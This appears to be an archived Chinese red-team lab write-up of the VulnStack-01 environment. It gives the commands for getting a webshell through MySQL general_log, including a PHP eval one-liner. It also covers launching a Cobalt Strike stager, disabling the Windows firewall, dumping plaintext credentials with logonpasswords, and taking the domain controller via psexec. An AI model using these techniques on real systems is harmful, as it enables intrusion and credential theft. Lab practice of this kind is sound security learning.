---
title: VulnStack--01
author: Y0n3er
blog_name: Y0n3er's Blog
blog_url: https://y0n3er.github.io/
source_url: https://y0n3er.github.io/2023/08/VulnStack-01
published_at: '2023-08-08'
archived_at: '2027-01-02'
category: 02-redteam-intranet
tags: []
summary: 环境搭建win7需要通外网，所以需要两张网卡，然后win7需要ping通kali、win2003、win2008然后开启win7的PHPstudy就行了，但是这里有个很疑惑的点就是win7可以ping通其它的机器，但是反过来就ping不通很奇怪，访问web服务又是正常的。。。
  外网渗透nmap先扫一波开放了80和330...
license: 版权归原作者所有
content_hash: sha256:45a1162401de841bbc52ff655c93127ca450b3f5c60613f310c210d464fa84ad
---

> **原文标题**：VulnStack--01
> **作者 / 博客**：Y0n3er（[Y0n3er's Blog](https://y0n3er.github.io/)）
> **原文链接**：<https://y0n3er.github.io/2023/08/VulnStack-01>
> **发布日期**：2023-08-08 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 环境搭建

win7需要通外网，所以需要两张网卡，然后win7需要ping通kali、win2003、win2008

![image-20230809113543512](./images/01.webp)

然后开启win7的PHPstudy就行了，但是这里有个很疑惑的点就是win7可以ping通其它的机器，但是反过来就ping不通很奇怪，访问web服务又是正常的。。。

## 外网渗透

nmap先扫一波

![image-20230809113835029](./images/02.webp)

开放了80和3306端口，先去看看80，是一个php探针，MySQL检测那里直接尝试root/root连接成功
接着直接访问phpmyadmin利用弱口令登录成功，网上看了看这个版本可以利用日志getshell，查看日志是否开启

```
show variables like 'general_log';
```

![image-20230809113854721](./images/03.webp)

未开启，那么直接开启它

```
set global general_log=on;
```

![image-20230809113910701](./images/04.webp)

更改日志文件路径，创建日志文件，这个路径就行从PHP探针那里得到的

```
set global general_log_file='C:\\phpStudy\\WWW\\shell.php';
```

然后往日志文件写入一句话木马

```
select '<?php @eval($_POST[cmd]);?>';
```

![image-20230809113921993](./images/05.webp)

蚁剑连接

![image-20230809113933689](./images/06.webp)

成功连接，外网结束，然后这里通过yxcms也是可以getshell

## 内网渗透

没怎么接触过内网学习一下。。。

### CS拿shell

Windows渗透这里直接上线cs，由于已经有了web的shell，所以就可以利用powershell形式的stager直接执行命令就好了，由于第一次使用cs所以在使用方法记录详细点

![image-20230809113943811](./images/07.webp)

![image-20230809113955865](./images/08.webp)

这里不能使用x64payload否则会失败，然后蚁剑执行生成的payload即可成功上线

![image-20230809114015844](./images/09.webp)

这里由于是靶机所以心跳时间（心跳时间是指上线的服务器和cs服务器的通信时间）即回显时间直接设置为0
然后执行systeminfo获取一下系统信息，CS的shell执行win的命令只需要在前面加个shell

```
shell systeminfo
```

![image-20230809114029205](./images/10.webp)

### 提权

![image-20230809114047888](./images/11.webp)

然后会创建一个监听，提权方式随便选个

![image-20230809114107629](./images/12.webp)

然后就会发现上线了一台system权限的主机

![image-20230809114121677](./images/13.webp)

然后看下CS上的炫酷界面

![image-20230809114129723](./images/14.webp)

### 横向移动

1. 首先查看防火墙状态

   ```
   shell netsh firewall show state
   ```

   ![image-20230809114150570](./images/15.webp)

   关闭防火墙

```
shell netsh advfirewall set allprofiles state off
```

![image-20230809114221821](./images/16.webp)

2. 常规信息收集
当前域内计算机列表：

```
net view
```

![image-20230809114234166](./images/17.webp)

三台机器，STU1就是win7，将目标列出

![image-20230809114246141](./images/18.webp)

抓取win7的明文密码，可以直接右键抓取，也可以命令

```
logonpasswords
```

![image-20230809114315475](./images/19.webp)

然后查看密码凭证

![image-20230809114332560](./images/20.webp)

域控列表

```
net dclist
```

![image-20230809114351647](./images/21.webp)

### 攻击域控

横向psexec拿下域控

![image-20230809114404836](./images/22.webp)

用户密码选择上面拿到的

![image-20230809114417979](./images/23.webp)

监听器新建一个smb监听器

![image-20230809114440021](./images/24.webp)

会话选择上面的任意一个

![image-20230809114502711](./images/25.webp)

然后运行，不知道为啥这里攻击失败了

![image-20230809114514883](./images/26.webp)

纯纯有毒，后面把靶机卸了重装可以了

![image-20230809114538195](./images/27.webp)

然后同样方法拿下域成员，这次的会话选择新上线的域控

![image-20230809114551973](./images/28.webp)

上线成功

![image-20230809114606935](./images/29.webp)

至此拿下域内所有机器，看看拓扑图

![image-20230809114617416](./images/30.webp)

## 总结

这个靶机也可以利用其它的漏洞拿msf来打，这里我主要为了学下CS所以全程内网用CS操作，感觉打靶机环境很多时候总是奇奇怪怪，一会儿行一会儿不行的，另外看靶机介绍有个痕迹清理，但是看了那么多wp好像没有人写
